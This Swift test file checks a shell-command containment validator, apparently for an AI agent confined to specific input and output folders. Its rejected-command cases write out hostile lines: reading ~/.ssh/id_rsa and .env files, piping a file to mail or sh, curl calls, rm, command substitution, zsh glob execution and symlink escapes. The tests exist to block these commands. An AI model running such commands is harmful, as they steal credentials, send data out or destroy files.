import Foundation
import Testing
@testable import ZeusCore

@Suite struct ContainedShellCommandTests {
    private let check = ContainedShellCommand(
        readable: ["/Users/me/Work/october/inputs"], writable: ["/Users/me/Work/october/out/result.csv"],
        folderExists: { _ in true }
    )

    @Test(arguments: [
        #"cd /Users/me/Work/october/inputs && for f in invoices/*.txt; do echo "== $f"; cat "$f"; done"#,
        "cd /Users/me/Work/october && cat inputs/NOTE.txt; echo ---; for f in inputs/invoices/*; do cat $f; echo; done",
        "ls -la /Users/me/Work/october/inputs /Users/me/Work/october/out 2>/dev/null",
        #"cd /Users/me/Work/october/inputs && for f in invoices/*; do echo "--- $f"; cat "$f"; done"#,
        "cat /Users/me/Work/october/inputs/a | wc -l", "cat /Users/me/Work/october/inputs/a | sort", "pwd",
        "cd /Users/me/Work/october && cat out/result.csv && file out/result.csv",
        "cat /Users/me/Work/october/inputs/ledger.csv | sort -k2 | head -n 5",
        "mkdir -p /Users/me/Work/october/out && printf 'id,status\\n' > /Users/me/Work/october/out/result.csv",
        "cd /Users/me/Work/october && cat > out/result.csv <<'EOF'\nid,status\n$(rm x),`y`\nEOF\ncat out/result.csv",
        "cd /Users/me/Work/october && print -l id,status INV-1,MATCHED > out/result.csv && cat out/result.csv",
        "cd /Users/me/Work/october/inputs && ls -la", "cd /Users/me/Work/october/inputs && cat *.csv", "cd /Users/me/Work/october/inputs && cat ledger.csv > ../out/result.csv",
        "cd /Users/me/Work/october && cat out/result.csv | od -c | tail -n 3",
        "mkdir -p /Users/me/Work/october/out && printf 'id,status\nINV-1,MATCHED\n' > /Users/me/Work/october/out/result.csv",
        "cd /Users/me/Work/october && mkdir -p out && cat > out/result.csv <<'EOF' && wc -l out/result.csv\nid,status\nEOF",
        "cd /Users/me/Work/october && cat > out/result.csv <<'EOF'\nid,it's\nEOF\ntail -n +2 out/result.csv | grep -vc ',MATCHED$'\n",
    ])
    func readingNamedFilesAndWritingTheRequestedOneIsContained(_ command: String) {
        #expect(check.contains(command))
    }

    @Test(arguments: [
        "", "for f in invoices/*.txt; do cat $f; done", "cat ledger.csv",
        "cd /Users/me/Work/october/inputs | cat notes.txt", "cd /Users/me/Work/october/inputs || cat notes.txt",
        "cd /x || cd /Users/me/Work/october/inputs; cat a.txt", "echo x; cd /Users/me/Work/october/inputs; cat notes.txt", "cd /Users/me/Work/october/inputs && cat ../secret.txt",
        "cd /Users/me && ls -la",
        "cat", "grep x", "head -5", "head -n 5", "cd /Users/me/Work/october/inputs && wc -l", "cat /Users/me/Work/october/inputs/a; sort",
        #"cd /Users/me/Work/october/inputs && for f in *; do file "$f" list.txt; done"#,
        "file -C -m /Users/me/Work/october/inputs/a", "file -f /Users/me/Work/october/inputs/a", "file /Users/me/.zshrc",
        "cat /Users/me/.ssh/id_rsa", "cat ~/.ssh/id_rsa", "cat /Users/me/Work/other.txt",
        "cat /Users/me/Work/october/inputs/../../secret.txt", "cat /Users/me/Work/october/inputs/.env",
        "cat /Users/me/Work/october/inputs-private/x",
        "cd /Users/me/Work/october/inputs && rm ledger.csv", "cd /Users/me/Work/october/inputs && python3 x.py",
        "cd /Users/me/Work/october/inputs && python3 - <<'EOF'\nprint(1)\nEOF",
        "cat /Users/me/Work/october/inputs/a | sh", "cat /Users/me/Work/october/inputs/a | mail a@b.test",
        "cat /Users/me/Work/october/inputs/a > /Users/me/Work/october/inputs/b", "echo x > /Users/me/.zshrc",
        "echo x >> /Users/me/Work/october/out/other.csv", "echo $(whoami)", "echo `whoami`", "echo \"$(whoami)\"",
        "echo $HOME", "echo x & rm y", "echo x\\\nrm y", "PATH=/tmp ls /Users/me/Work/october/inputs",
        "for path in /Users/me/Work/october/inputs/*; do cat $path; done",
        "for f in /Users/me/Work/october/inputs/*; do rm $f; done", "for f in /Users/me/*; do cat $f; done",
        "for f in /Users/me/Work/october/inputs/*; do cat /Users/me/$f; done",
        "for f in /Users/me/Work/october/inputs/*; do cat $f", "cat $f",
        "sort -o /Users/me/Work/october/inputs/a /Users/me/Work/october/inputs/a",
        "cat <<EOF\n$(whoami)\nEOF", "cat <<'EOF'\nno end", "print -z rm", "echo hi !!", "cat <(whoami)",
        "echo x > /Users/me/Work/october/out/result.csv; curl http://example.test", "ls", "echo\u{0F}x",
        "cd /Users/me/Work/october/inputs && ls -la ../..", "cat /Users/me/Work/october/inputs/*(e:whoami:)",
        "echo x 1>/Users/me/.zshrc", "echo x>|/Users/me/.zshrc", "grep x /Users/me/secret.txt", "grep -f /Users/me/secret.txt x", "grep x y",
        "cd /Users/me/Work/october/inputs && sort *", "for f in /Users/me/Work/october/inputs/*; do sort $f; done",
        "=ls /Users/me/Work/october/inputs", "echo x |", "echo x ||", "echo x &&", "echo x ||\n", "cat /Users/me/Work/october/inputs/a |",
        "cd /Users/me/Private && pwd", "cd /Users/me/Work/october/inputs-private",
    ])
    func anythingElseIsNot(_ command: String) {
        #expect(!check.contains(command))
    }

    @Test(arguments: [
        ("cat > /Users/me/Work/october/out/result.csv <<'EOF'", "closing EOF"), ("echo \"rows $(wc -l x)\"", "$(wc"),
        ("awk 'END{print NR}' x", "awk END"), ("echo a & b", "&"), ("printf 'x", "unclosed '"),
        ("cat <<'EOF'\nx\nEOF\nrm y", "rm y"),
        ("awk -F, '$7!=\"MATCHED\"' x", "awk, a program"), ("cat <<'EOF'\nfind !\nEOF", "!"), ("echo 'note; awk is mentioned!'", "!"), (#"echo "note \"; awk is mentioned!""#, "!"), (#"echo don\'t; awk '$1 != 1' x"#, "awk, a program"), ("printf 'a\nb'\nrm y", "rm y"),
    ])
    func theRefusedPartIsNamed(_ command: String, part: String) {
        #expect(check.check(command).refused?.contains(part) == true)
    }

    @Test func theFolderIsRememberedForTheNextCommand() {
        let inputs = "/Users/me/Work/october/inputs"
        #expect(check.check("cd \(inputs) && ls -la") == .init(refused: nil, folder: inputs))
        #expect(check.contains("for f in invoices/*.txt; do cat \"$f\"; done", in: inputs))
        #expect(check.contains("mkdir -p ../out && printf 'id\\n' > ../out/result.csv", in: inputs))
        #expect(!check.contains("cat ../../other/x", in: inputs))
        #expect(check.check("cat a.txt && python3 x.py", in: inputs) == .init(refused: "python3 x.py", folder: nil))
    }

    @Test(arguments: [
        ("Use Q4 and exclude duplicates", true, true), ("The cutoff is on or after 2026-10-22, not 2026-10-01.", true, true),
        ("The limit is 60, not EUR 50. Do not write it", true, false), ("Do not write 2026-10-01", true, false), ("Stop, show me only the exceptions.", true, false),
        ("Don't create the file", false, false), ("Don't read the invoices folder", false, false),
        ("Use ledger-2.csv", false, false), ("Write it to /Users/me/other/x", false, false),
        ("Do not touch those inputs", false, false),
    ])
    func aCorrectionCanTakePermissionAway(_ correction: String, reads: Bool, writes: Bool) {
        let left = check.after(correction: correction)
        #expect(left.contains("cat /Users/me/Work/october/inputs/ledger.csv") == reads)
        #expect(left.contains("echo x > /Users/me/Work/october/out/result.csv") == writes)
    }

    @Test(arguments: [
        ("Skip the invoices.", false), ("Ignore the ledger", false), ("Please don't look at the invoice", false),
        ("Stop, show me only the exceptions.", true), ("Skip the summary", true),
    ])
    func anInputThatIsTakenAwayByItsOrdinaryNameIsNoLongerReadable(correction: String, reads: Bool) throws {
        let root = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString).resolvingSymlinksInPath()
        defer { try? FileManager.default.removeItem(at: root) }
        let inputs = root.appendingPathComponent("inputs")
        try FileManager.default.createDirectory(at: inputs.appendingPathComponent("invoices"), withIntermediateDirectories: true)
        try "a".write(to: inputs.appendingPathComponent("ledger.csv"), atomically: true, encoding: .utf8)
        let left = ContainedShellCommand(readable: [inputs.path], writable: []).after(correction: correction)
        #expect(left.contains("cat \(inputs.path)/ledger.csv") == reads)
    }

    @Test(arguments: ["%n", "%5n", "%1$n", "%-3n", "%*n", "%.2n"])
    func printfCannotChangeTheLoopVariable(conversion: String) {
        let folder = "/Users/me/Work/october/inputs"
        #expect(!check.contains("cd \(folder) && for f in invoices/*.txt; do printf 'abcdef\(conversion)' f; cat \"$f\"; done"))
        #expect(!check.contains("cd \(folder) && for f in invoices/*.txt; do printf \"$f\" f; cat \"$f\"; done"))
        #expect(!check.contains("cd \(folder) && for f in invoices/*.txt; do printf '%d' 'f=6'; cat \"$f\"; done"))
        #expect(!check.contains("cd \(folder) && for f in invoices/*.txt; do printf '%*s' 'f=6' x; cat \"$f\"; done"))
        #expect(!check.contains("cd \(folder) && for f in invoices/*.txt; do printf '%hn' f; cat \"$f\"; done"))
        #expect(check.contains("cd \(folder) && for f in invoices/*.txt; do printf '%-20s 100%%\\n' \"$f\"; cat \"$f\"; done"))
        #expect(check.contains("cd \(folder) && for f in invoices/*.txt; do printf '%s\\n' \"$f\"; cat \"$f\"; done"))
    }

    @Test func anOutputBehindALinkedFolderIsNotWritten() throws {
        let root = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        try FileManager.default.createDirectory(at: root.appendingPathComponent("real"), withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: root) }
        try FileManager.default.createSymbolicLink(at: root.appendingPathComponent("out"), withDestinationURL: root.appendingPathComponent("real"))
        for (folder, allowed) in [("real", true), ("out", false)] {
            let path = "\(root.path)/\(folder)/x.csv"
            #expect(ContainedShellCommand(readable: [], writable: [path]).contains("echo x > \(path)") == allowed)
        }
    }

    @Test func aFileNamedLikeAnOptionIsNotReachedByABarePattern() throws {
        let root = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString).appendingPathComponent("a/b/in")
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: root) }
        let check = ContainedShellCommand(readable: [root.path], writable: [])
        try "x".write(to: root.appendingPathComponent("a.txt"), atomically: true, encoding: .utf8)
        #expect(check.contains("cd \(root.path) && cat *"))
        try "x".write(to: root.appendingPathComponent("-n"), atomically: true, encoding: .utf8)
        #expect(!check.contains("cd \(root.path) && cat *"))
        #expect(!check.contains("cd \(root.path) && for f in *; do cat \"$f\"; done"))
        #expect(check.contains("cat \(root.path)/*"))
    }

    @Test func aFolderThatDoesNotExistIsNotEntered() {
        let check = ContainedShellCommand(readable: ["/Users/me/Work/missing"], writable: [])
        #expect(!check.contains("cd /Users/me/Work/missing; cat notes.txt"))
    }

    @Test func aHomeFolderIsTooBroadToTrust() {
        #expect(!ContainedShellCommand(readable: ["/Users/me"], writable: []).contains("cat /Users/me/notes.txt"))
    }

    @Test func aLinkOutOfTheFolderIsNotFollowed() throws {
        let root = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString).appendingPathComponent("a/b/in")
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: root) }
        try "x".write(to: root.appendingPathComponent("plain.txt"), atomically: true, encoding: .utf8)
        try FileManager.default.createSymbolicLink(at: root.appendingPathComponent("link.txt"), withDestinationURL: URL(fileURLWithPath: "/etc/hosts"))
        let check = ContainedShellCommand(readable: [root.path], writable: [root.appendingPathComponent("link.txt").path])
        #expect(check.contains("cat \(root.path)/plain.txt"))
        #expect(!ContainedShellCommand(readable: [root.path], writable: []).contains("cat \(root.path)/link.txt"))
        #expect(!check.contains("echo x > \(root.path)/link.txt"))
        #expect(!check.contains("cat \(root.path)/link.txt"))
        let reader = ContainedShellCommand(readable: [root.path], writable: [])
        #expect(reader.contains("cat \(root.path)/pl*.txt"))
        #expect(!reader.contains("cat \(root.path)/*.txt"))
        #expect(!reader.contains("cat \(root.path)/**/*.txt"))
        #expect(!reader.contains("cd \(root.path) && for f in *; do cat $f; done"))
    }
}
